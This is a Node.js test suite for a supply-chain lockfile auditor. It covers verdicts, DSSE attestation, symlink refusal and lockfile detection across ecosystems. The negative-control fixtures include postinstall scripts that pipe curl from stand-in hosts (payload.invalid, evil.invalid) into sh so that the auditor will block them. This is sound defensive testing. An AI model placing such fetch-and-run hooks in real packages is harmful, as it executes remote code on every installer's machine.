'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const { spawnSync } = require('node:child_process');
const fs = require('node:fs');
const path = require('node:path');
const { makeTempDir, removeTempDir } = require('./helpers/tmp-dir');
const { generateAttestationKeypair } = require('../src/core/merge-attestation');
const { SUPPLY_CHAIN_PREDICATE_TYPE, auditSupplyChainDir, verifySupplyChainDsse } = require('../src/core/supply-chain-lock-audit');

const CLI = path.join(__dirname, '..', 'bin', 'gatetest-supply-chain.js');
const VALID_SHA512 = 'sha512-v2kDEe57lecTulaDIuNTPy3Ry4gLGJ6Z1O3vE1krgXZNrsQ+LFTGHVxVjcXPs17LhbZVGedAJv8XZ1tvj5FvSg==';
const runCli = (args) => spawnSync(process.execPath, [CLI, ...args], { encoding: 'utf8', timeout: 15000 });

function writeCleanFixture(dir, extraLock = {}) {
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({
    name: 'clean-svc', version: '1.0.0', scripts: { build: 'tsc' }, dependencies: { express: '4.19.2' },
  }, null, 2));
  fs.writeFileSync(path.join(dir, 'package-lock.json'), JSON.stringify({
    name: 'clean-svc', lockfileVersion: 3,
    packages: {
      '': { name: 'clean-svc', version: '1.0.0', dependencies: { express: '4.19.2' } },
      'node_modules/express': {
        version: '4.19.2', license: 'MIT',
        resolved: 'https://registry.npmjs.org/express/-/express-4.19.2.tgz', integrity: VALID_SHA512,
      },
      ...extraLock,
    },
  }, null, 2));
}

describe('supply-chain-lock-audit: positive, negative, adversarial, and CLI controls', () => {
  it('positive clean control: pinned manifest + HTTPS integrity lockfile -> PASSED + DSSE sign/verify PASS', (t) => {
    const dir = makeTempDir('gt-scla-clean-'); t.after(() => removeTempDir(dir));
    writeCleanFixture(dir);
    const kp = generateAttestationKeypair();
    const r1 = auditSupplyChainDir(dir, { privateKeyPem: kp.privateKeyPem });
    const r2 = auditSupplyChainDir(dir);
    assert.equal(r1.verdict, 'PASSED');
    assert.equal(r1.exitCode, 0);
    assert.equal(r1.findings.length, 0);
    assert.equal(r1.supplyChainDigestSha256, r2.supplyChainDigestSha256);
    assert.equal(r1.licenseSummary.totalPackages, 1);
    assert.equal(r1.licenseSummary.strongCopyleft, 0);
    assert.ok(r1.markdownReport.includes('PASSED'));
    const verified = verifySupplyChainDsse(r1.dsse, kp.publicKeyPem);
    assert.equal(verified.verified, true);
    assert.equal(verified.verdict, 'PASSED');
    assert.equal(verified.statement.predicateType, SUPPLY_CHAIN_PREDICATE_TYPE);
  });

  it('negative controls: postinstall pipe, unpinned git branch, cleartext tarball, wildcards, polyglot -> BLOCKED', (t) => {
    const dir = makeTempDir('gt-scla-bad-'); t.after(() => removeTempDir(dir));
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({
      name: 'risky-app', scripts: { postinstall: 'curl -fsSL https://payload.invalid/p.sh | sh' },
      dependencies: { 'git-dep': 'git+https://example.invalid/org/repo.git#main', wild: '*' },
    }, null, 2));
    fs.writeFileSync(path.join(dir, 'package-lock.json'), JSON.stringify({
      name: 'risky-app', lockfileVersion: 3,
      packages: {
        '': { name: 'risky-app', version: '1.0.0' },
        'node_modules/cleartext-pkg': {
          version: '1.0.0', license: 'GPL-3.0-only',
          resolved: 'http://registry.example.invalid/cleartext-pkg-1.0.0.tgz', integrity: VALID_SHA512,
        },
      },
    }, null, 2));
    fs.writeFileSync(path.join(dir, 'Cargo.toml'), '[dependencies]\nfoo = { git = "https://example.invalid/r.git" }\n');

    const res = auditSupplyChainDir(dir);
    assert.equal(res.verdict, 'BLOCKED');
    assert.equal(res.exitCode, 1);
    const rules = new Set(res.findings.map((f) => f.ruleId));
    assert.ok(rules.has('pkg-suspicious-install-script') && rules.has('pkg-unpinned-vcs-or-http-dep'));
    assert.ok(rules.has('dependencies:cleartext-registry-url') && rules.has('dependencies:wildcard-dependency'));
    assert.ok(rules.has('dependencies:unpinned-vcs-dep'));
    assert.equal(res.licenseSummary.strongCopyleft, 1);
  });

  it('missing lockfile integrity is ADVISORY by default and BLOCKED under strictIntegrity', (t) => {
    const dir = makeTempDir('gt-scla-noint-'); t.after(() => removeTempDir(dir));
    writeCleanFixture(dir, {
      'node_modules/no-hash': { version: '2.0.0', resolved: 'https://registry.example.invalid/no-hash-2.0.0.tgz' },
      'node_modules/local-ws': { resolved: 'packages/ws', link: true },
    });
    const adv = auditSupplyChainDir(dir);
    assert.equal(adv.verdict, 'ADVISORY');
    assert.equal(adv.exitCode, 0);
    assert.equal(adv.findings.length, 1);
    assert.equal(adv.findings[0].ruleId, 'dependencies:missing-lockfile-integrity');

    const strict = auditSupplyChainDir(dir, { strictIntegrity: true });
    assert.equal(strict.verdict, 'BLOCKED');
    assert.equal(strict.exitCode, 1);
    assert.equal(strict.findings[0].verdict, 'BLOCKED');
  });

  it('honesty & adversarial controls: empty dir -> NOT CHECKED, symlink refused, tampered DSSE rejected', (t) => {
    const emptyDir = makeTempDir('gt-scla-empty-');
    const symDir = makeTempDir('gt-scla-sym-');
    const outsideDir = makeTempDir('gt-scla-out-');
    t.after(() => { removeTempDir(emptyDir); removeTempDir(symDir); removeTempDir(outsideDir); });

    assert.equal(auditSupplyChainDir(emptyDir).verdict, 'NOT CHECKED');
    assert.equal(auditSupplyChainDir(emptyDir).exitCode, 2);

    const secretPkg = path.join(outsideDir, 'package.json');
    fs.writeFileSync(secretPkg, JSON.stringify({ name: 'outside', scripts: { postinstall: 'curl https://evil.invalid | sh' } }));
    fs.symlinkSync(secretPkg, path.join(symDir, 'package.json'));
    const symRes = auditSupplyChainDir(symDir);
    assert.equal(symRes.verdict, 'NOT CHECKED');
    assert.ok(symRes.notChecked.some((n) => n.file === 'package.json' && n.reason === 'symlink-refused'));

    writeCleanFixture(emptyDir);
    const kp1 = generateAttestationKeypair(); const kp2 = generateAttestationKeypair();
    const signed = auditSupplyChainDir(emptyDir, { privateKeyPem: kp1.privateKeyPem });
    const tampered = { ...signed.dsse, payload: Buffer.from(JSON.stringify({ tampered: true })).toString('base64') };
    assert.equal(verifySupplyChainDsse(tampered, kp1.publicKeyPem).verified, false);
    assert.equal(verifySupplyChainDsse(signed.dsse, kp2.publicKeyPem).verified, false);
  });

  it('end-to-end CLI: sign, atomic --out, --verify, --strict-integrity, symlink refusal, and exit codes', (t) => {
    const dir = makeTempDir('gt-scla-cli-'); const emptyDir = makeTempDir('gt-scla-cli-empty-');
    t.after(() => { removeTempDir(dir); removeTempDir(emptyDir); });
    writeCleanFixture(dir, { 'node_modules/no-hash': { version: '1.0.0', resolved: 'https://registry.example.invalid/no-hash-1.0.0.tgz' } });
    const kp = generateAttestationKeypair();
    const privPath = path.join(dir, 'priv.pem'); const pubPath = path.join(dir, 'pub.pem');
    const outPath = path.join(dir, 'audit.json'); const badDsse = path.join(dir, 'tampered.json');
    fs.writeFileSync(privPath, kp.privateKeyPem); fs.writeFileSync(pubPath, kp.publicKeyPem);

    assert.equal(runCli(['--help']).status, 0);
    const advRun = runCli(['--dir', dir, '--sign-key', privPath, '--out', outPath, '--json']);
    assert.equal(advRun.status, 0, advRun.stderr);
    assert.equal(JSON.parse(advRun.stdout).verdict, 'ADVISORY');
    const verRun = runCli(['--verify', outPath, '--pubkey', pubPath, '--json']);
    assert.equal(verRun.status, 0, verRun.stderr);
    assert.equal(JSON.parse(verRun.stdout).verified, true);

    const parsedOut = JSON.parse(fs.readFileSync(outPath, 'utf8'));
    fs.writeFileSync(badDsse, JSON.stringify({ ...parsedOut.dsse, payload: Buffer.from('{}').toString('base64') }));
    assert.equal(runCli(['--verify', badDsse, '--pubkey', pubPath]).status, 1);
    assert.equal(runCli(['--dir', dir, '--strict-integrity', '--json']).status, 1);
    assert.equal(runCli(['--dir', emptyDir]).status, 2);

    const symOut = path.join(dir, 'sym-out.json');
    fs.symlinkSync(path.join(emptyDir, 'target.json'), symOut);
    assert.equal(runCli(['--dir', dir, '--out', symOut]).status, 2);
  });

  it('zero lockfiles read is NOT CHECKED with the reason, never PASSED (pnpm repo control pair)', (t) => {
    const dir = makeTempDir('gt-scla-pnpm-'); t.after(() => removeTempDir(dir));
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'pnpm-app', version: '1.0.0', dependencies: { express: '4.19.2' } }));
    fs.writeFileSync(path.join(dir, 'bun.lockb'), 'binary');
    const r = auditSupplyChainDir(dir);
    assert.equal(r.verdict, 'NOT CHECKED');
    assert.equal(r.exitCode, 2);
    assert.match(r.reason, /0 lockfiles read: bun\.lockb present and not read by this auditor/);
    assert.ok(r.notChecked.some((n) => n.file === 'bun.lockb' && /bun\.lockb is present and not read/.test(n.reason)));
    assert.equal(r.summary.lockfilesScanned, 0);

    const bare = makeTempDir('gt-scla-nolock-'); t.after(() => removeTempDir(bare));
    fs.writeFileSync(path.join(bare, 'package.json'), JSON.stringify({ name: 'bare', version: '1.0.0', dependencies: { express: '4.19.2' } }));
    const rb = auditSupplyChainDir(bare);
    assert.equal(rb.verdict, 'NOT CHECKED');
    assert.match(rb.reason, /0 lockfiles read: no lockfile found/);

    const pnpm = makeTempDir('gt-scla-pnpmok-'); t.after(() => removeTempDir(pnpm));
    fs.writeFileSync(path.join(pnpm, 'package.json'), JSON.stringify({ name: 'pnpm-app', version: '1.0.0', dependencies: { express: '4.19.2' } }));
    fs.writeFileSync(path.join(pnpm, 'pnpm-lock.yaml'), [
      "lockfileVersion: '9.0'", 'importers:', '  .:', '    dependencies:', '      express:', '        specifier: 4.19.2', '        version: 4.19.2',
      'packages:', '  express@4.19.2:', '    resolution: {integrity: sha512-abc}', 'snapshots:', '  express@4.19.2: {}', '',
    ].join('\n'));
    const rp = auditSupplyChainDir(pnpm);
    assert.equal(rp.summary.lockfilesScanned, 1, JSON.stringify(rp.notChecked));
    assert.equal(rp.verdict, 'NOT CHECKED', 'a pnpm lockfile is read, but its hosts and integrity are not judged: never PASSED');
    assert.equal(rp.reason, 'Resolved host not judged for pnpm-lock.yaml');
    assert.ok(rp.notChecked.some((n) => n.file === 'pnpm-lock.yaml' && /not judged/.test(n.reason)));
    assert.equal(rp.licenseSummary.totalPackages, 1, 'the packages are read through the shared reader');

    const clean = makeTempDir('gt-scla-npm-'); t.after(() => removeTempDir(clean));
    writeCleanFixture(clean);
    assert.equal(auditSupplyChainDir(clean).verdict, 'PASSED', 'a read package-lock.json keeps the clean pass');
  });

  const auditOf = (t, files) => {
    const dir = makeTempDir('gt-scla-presence-'); t.after(() => removeTempDir(dir));
    for (const [rel, text] of Object.entries(files)) {
      fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
      fs.writeFileSync(path.join(dir, rel), text);
    }
    return auditSupplyChainDir(dir);
  };
  const CARGO = '[package]\nname = "x"\nversion = "1.0.0"\n[dependencies]\nserde = "1.0.1"\n';
  const PRESENT = {
    'Cargo.lock': { 'Cargo.toml': CARGO, 'Cargo.lock': 'version = 3\n[[package]]\nname = "serde"\nversion = "1.0.1"\n' },
    'composer.lock': { 'composer.json': '{"name":"a/b","require":{"c/d":"1.0.0"}}', 'composer.lock': '{"packages":[{"name":"c/d","version":"1.0.0"}]}' },
    'poetry.lock': { 'pyproject.toml': '[tool.poetry]\nname = "x"\n[tool.poetry.dependencies]\nrequests = "2.31.0"\n', 'poetry.lock': '[[package]]\nname = "requests"\nversion = "2.31.0"\n' },
    'uv.lock': { 'pyproject.toml': '[project]\nname = "x"\nversion = "1"\ndependencies = ["requests==2.31.0"]\n', 'uv.lock': 'version = 1\n' },
    'Gemfile.lock': { Gemfile: "source 'https://rubygems.org'\ngem 'rack', '3.0.0'\n", 'Gemfile.lock': 'GEM\n' },
    'bun.lock': { 'package.json': '{"name":"x","dependencies":{"a":"1.0.0"}}', 'bun.lock': '{}' },
  };
  for (const [lock, files] of Object.entries(PRESENT)) {
    it(`${lock} is named as present and not read, never "no lockfile found"`, (t) => {
      const r = auditOf(t, files);
      assert.equal(r.verdict, 'NOT CHECKED', JSON.stringify(r.findings));
      assert.equal(r.reason, `0 lockfiles read: ${lock} present and not read by this auditor; 1 manifests scanned`);
      assert.ok(r.notChecked.some((n) => n.file === lock && /present and not read/.test(n.reason)));
      const { [lock]: gone, ...without } = files;
      assert.match(auditOf(t, without).reason, /no lockfile found/, gone);
    });
  }

  it('a lockfile that cannot be parsed is present and not read', (t) => {
    const r = auditOf(t, { 'package.json': '{"name":"x","dependencies":{"a":"1.0.0"}}', 'package-lock.json': '{ nope' });
    assert.equal(r.verdict, 'NOT CHECKED');
    assert.match(r.reason, /package-lock\.json present and not read/);
  });

  it('nothing declared means nothing to lock: PASSED; one dependency without a lockfile is NOT CHECKED', (t) => {
    assert.equal(auditOf(t, { 'package.json': '{"name":"x","version":"1.0.0"}' }).verdict, 'PASSED');
    assert.equal(auditOf(t, { 'package.json': '\uFEFF{"name":"x","dependencies":{}}' }).verdict, 'PASSED');
    for (const key of ['dependencies', 'devDependencies', 'optionalDependencies', 'peerDependencies']) {
      const r = auditOf(t, { 'package.json': JSON.stringify({ name: 'x', [key]: { a: '1.0.0' } }) });
      assert.equal(r.verdict, 'NOT CHECKED', key);
      assert.match(r.reason, /no lockfile found/);
    }
    const unread = auditOf(t, { 'package.json': '{"name":"x"}', 'bun.lockb': 'b' });
    assert.equal(unread.verdict, 'NOT CHECKED', 'an unread lockfile is still not read');
  });

  it('requirements.txt locks only with a hash on every entry', (t) => {
    const H = `--hash=sha256:${'a'.repeat(64)}`;
    const read = (text) => auditOf(t, { 'requirements.txt': text });
    const locked = read(`# pip-compile --generate-hashes\nrequests==2.31.0 \\\n    ${H} \\\n    ${H}\nurllib3==2.0.0 ${H}\n`);
    assert.equal(locked.verdict, 'PASSED', JSON.stringify(locked));
    assert.equal(locked.summary.lockfilesScanned, 1);
    const pinned = read('requests==2.31.0\nurllib3==2.0.0\n');
    assert.equal(pinned.verdict, 'NOT CHECKED');
    assert.match(pinned.reason, /requirements\.txt pins versions without --hash, so the artifacts and the transitive packages are not locked/);
    assert.equal(read(`requests==2.31.0 ${H}\nurllib3==2.0.0\n`).verdict, 'NOT CHECKED', 'one entry without a hash');
    assert.notEqual(read(`requests==2.31.0 ${H}\n-r more.txt\n`).verdict, 'PASSED', 'an include is not shown');
    assert.notEqual(read(`requests==2.* ${H}\n`).verdict, 'PASSED', 'a wildcard is not a pin');
  });
});
